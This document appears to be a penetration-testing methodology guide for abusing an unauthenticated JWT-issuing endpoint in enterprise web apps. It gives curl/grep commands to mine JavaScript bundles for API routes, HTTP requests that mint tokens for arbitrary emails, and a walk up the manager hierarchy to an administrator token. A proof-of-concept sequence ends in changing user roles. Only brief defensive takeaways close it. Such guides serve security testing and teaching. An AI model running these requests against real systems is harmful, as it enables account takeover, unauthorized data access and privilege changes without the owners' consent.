# Unauthenticated JWT Generation Endpoint — Full Authentication Bypass

## Overview

Some enterprise applications expose JWT generation endpoint (often internal admin or impersonation feature) without authentication controls on API layer itself. Attacker who discovers this endpoint can obtain valid session token for any user by supplying only email address — no password or MFA is required. When combined with user directory endpoint that exposes role and organizational hierarchy information, attacker can enumerate privileged accounts and escalate to full administrative access.

## Indicators of Vulnerability

- JavaScript source bundles (Angular, React, Vue) contain references to functions like `createJWT`, `generateToken`, `actAs`, or `loginAs`
- application has "impersonate user" or "act as" feature visible in admin UI — underlying API endpoint may lack authentication enforcement
- user search or directory endpoint (`/api/findByEmail`, `/api/users/search`) returns role, group, and hierarchy information without requiring elevated privileges
- Route guards are implemented only in client-side framework (Angular `CanActivate`, React router guards) with no server-side enforcement
- JWT generation endpoint accepts simple JSON body with email field and returns token with no additional factors required
- Corporate email format is predictable (e.g., `firstname.lastname@company.com`)

## Exploitation Methodology

### Step 1: Analyze client-side JavaScript for API endpoints

Download and deobfuscate application's JavaScript bundles. Search for authentication-related API calls:

```bash
# Fetch and search application JS for token generation patterns:
curl -s https://target.example.com/main.*.js | grep -oP '(createJWT|generateToken|actAs|loginAs|impersonate)[^"]*'

# Extract all API endpoint strings:
curl -s https://target.example.com/main.*.js | grep -oP '"(/api/[^"]+)"' | sort -u

# Look for user lookup endpoints:
curl -s https://target.example.com/main.*.js | grep -oP '"(/api/(findByEmail|users|search)[^"]+)"'

# Look for hardcoded client_id, API base URLs, or internal hostnames:
curl -s https://target.example.com/main.*.js | grep -oP '(client_id|apiUrl|baseUrl)\s*[:=]\s*"[^"]+"'
```

### Step 2: Test JWT generation endpoint without authentication

```http
POST /api/createJWT HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "test.user@company.com"}
```

If endpoint returns JWT without requiring `Authorization` header or session cookie, it is unauthenticated. Decode response token to confirm it is valid, signed JWT for specified user:

```bash
# Decode the returned token (no key needed — payload is base64url):
echo "<RETURNED_TOKEN>" | cut -d'.' -f2 | base64 -d 2>/dev/null | jq .
# Verify the email/sub fields match the input
```

### Step 3: Set JWT as session credential

Use token as cookie or Authorization header to authenticate subsequent API requests:

```http
GET /api/v1/dashboard HTTP/1.1
Host: target.example.com
Cookie: jwt=<GENERATED_TOKEN>
# OR
Authorization: Bearer <GENERATED_TOKEN>
```

### Step 4: Bypass client-side route guards (if needed for UI exploration)

Angular, React, and similar SPAs implement route guards in JavaScript. These can be patched in browser console for exploratory access, though all sensitive actions depend on API layer:

```javascript
// Angular CanActivate/CanActivateChild bypass (browser console):
// Locate the guard class and patch the canActivate method to return true.
// This unlocks all frontend routes but does NOT bypass API authentication.
// Only useful for mapping hidden UI features — API calls still need valid JWTs.
```

### Step 5: Enumerate privileged accounts via user directory

Use session token obtained in Step 3 to query user directory and identify accounts with elevated roles:

```http
GET /api/findByEmail?email=firstname.lastname@company.com HTTP/1.1
Host: target.example.com
Cookie: jwt=<GENERATED_TOKEN>

# Response includes: user details, assigned role, manager hierarchy (with manager email addresses)
# Follow the manager chain to find accounts with Regional Admin → Global Admin → System Admin roles
```

### Step 6: Escalate to privileged account

```
Escalation path:
1. Find any employee name via LinkedIn, company directory, or error messages
2. Construct the predictable email: firstname.lastname@company.com
3. POST to /api/createJWT with that email → receive valid JWT
4. Call /api/findByEmail → identify manager's email
5. Repeat up the hierarchy until a System Admin or equivalent is found
6. POST to /api/createJWT with the admin email → full administrative JWT
```

```http
POST /api/createJWT HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "admin.user@company.com"}

# Response: valid JWT for the admin account
# No password, MFA, or prior session required
```

## Example Requests and Responses

**Unauthenticated JWT generation — initial access:**

```http
POST /api/createJWT HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "regular.user@company.com"}

HTTP/1.1 200 OK
Content-Type: application/json

{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6InJlZ3VsYXIudXNlckBjb21wYW55LmNvbSIsInJvbGUiOiJ1c2VyIn0.XXXXX"
  // Valid signed JWT — no authentication was required to generate it
}
```

**User directory enumeration:**

```http
GET /api/findByEmail?email=regular.user@company.com HTTP/1.1
Host: target.example.com
Cookie: jwt=<GENERATED_TOKEN>

HTTP/1.1 200 OK
{
  "id": 12345,
  "email": "regular.user@company.com",
  "role": "User",
  "manager": {
    "email": "regional.admin@company.com",    // Next target in escalation chain
    "role": "Regional Admin"
  }
}
```

**Privilege escalation — generate admin JWT:**

```http
POST /api/createJWT HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "system.admin@company.com"}        // Discovered via manager chain traversal

HTTP/1.1 200 OK
{"token": "eyJ...ADMIN_JWT..."}
# This token grants System Admin access to all data and user management functions
```

## Validation and Impact Demonstration

**CONFIRM:** Call JWT generation endpoint without any authentication headers or cookies. If valid JWT is returned, endpoint is unauthenticated. Decode token to confirm it contains email address supplied in request body.

**EXPLOIT:**
1. Generate JWT for known low-privilege account
2. Use user directory to traverse management hierarchy
3. Generate JWT for highest-privilege account found
4. Use admin JWT to access all data, modify user accounts, and perform destructive operations

**POC progression:**
1. `POST /api/createJWT {"email":"employee@company.com"}` → JWT (no auth required)
2. `GET /api/findByEmail?email=employee@company.com` with JWT → reveals manager chain
3. `POST /api/createJWT {"email":"sysadmin@company.com"}` → admin JWT
4. `GET /api/v1/admin/users` with admin JWT → full user list returned
5. `GET /api/v1/admin/projects` → all project data returned
6. `PUT /api/v1/admin/users/12345/role {"role":"SystemAdmin"}` → privilege modification confirmed

## Key Takeaways

- Debug, impersonation, and "act as" features are legitimate for internal tooling but must be protected by server-side authentication and authorization checks — never by client-side guards alone. Client-side route guards are trivially bypassed in any browser.
- pattern of exposing JWT generation without authentication is more common in enterprise systems built rapidly with internal tooling assumptions. Review all endpoints that generate or issue tokens, even those intended as admin-only features.
- User directory endpoints that expose organizational hierarchy and role information create reliable escalation path when combined with JWT generation bypass. Combination of two is significantly more severe than either in isolation.
- Predictable corporate email formats (first.last@company.com) reduce reconnaissance barrier to zero when combined with public employee directories such as LinkedIn.
- Severity: **P1** (unauthenticated full system takeover) — attacker gains generate valid session tokens for any user, including administrators, with no credentials.
